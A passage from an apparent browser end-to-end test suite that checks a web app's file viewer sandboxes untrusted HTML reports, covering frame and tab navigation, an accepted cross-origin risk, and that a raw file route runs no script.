        expect(r.hits).toEqual([`/nav?ctx=frame&${leak}`, `/nav?ctx=tab&${leak}`]);
        // The app itself stays where it was; only the frame navigated.
        expect(r.appUrlAfterFrame).toStartWith(`${served.password!.origin}/?`);
        expect(r.tabUrl).toStartWith(`${attackerOrigin}/nav?ctx=tab`);
      } finally {
        await r.opened.context.close();
      }
    }, 60_000);

    test("accepted risk (#1084 ruling): the new tab shows untrusted content under the app's host", async () => {
      const opened = await openViewer("password", "voyage/report.html");
      try {
        const tab = await openInTab(opened);
        expect(new URL(tab.url()).origin).toBe(served.password!.origin);
        expect(await tab.evaluate(() => window.origin)).toBe("null");
      } finally {
        await opened.context.close();
      }
    }, 60_000);

    test("the non-interactive raw route still runs no script", async () => {
      const opened = await openViewer("password", "voyage/report.html");
      try {
        const raw = await opened.context.newPage();
        // REPORT writes #ran synchronously before its first await. Native load
        // includes that inline-script opportunity, including when CSP is broken.
        await raw.goto(
          `${served.password!.origin}/api/files/content?path=voyage%2Freport.html&raw=1`,
          { waitUntil: "load" },
        );
        expect(await raw.locator("#ran").textContent()).toBe("Script did not run");
      } finally {
        await opened.context.close();
      }
    }, 60_000);
  },
);
